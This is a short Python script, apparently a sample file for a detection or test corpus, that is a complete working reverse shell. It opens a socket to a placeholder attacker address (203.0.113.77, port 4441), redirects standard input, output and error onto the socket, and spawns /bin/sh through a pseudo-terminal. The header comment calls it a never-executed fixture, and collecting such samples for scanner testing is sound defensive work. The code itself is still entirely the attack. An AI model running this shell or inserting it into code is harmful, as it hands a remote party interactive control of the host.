#!/usr/bin/env python3
# staged python PTY reverse shell fixture (static corpus sample - never executed)
import socket, subprocess, os, pty

RHOST = "203.0.113.77"
RPORT = 4441

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((RHOST, RPORT))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
pty.spawn("/bin/sh")
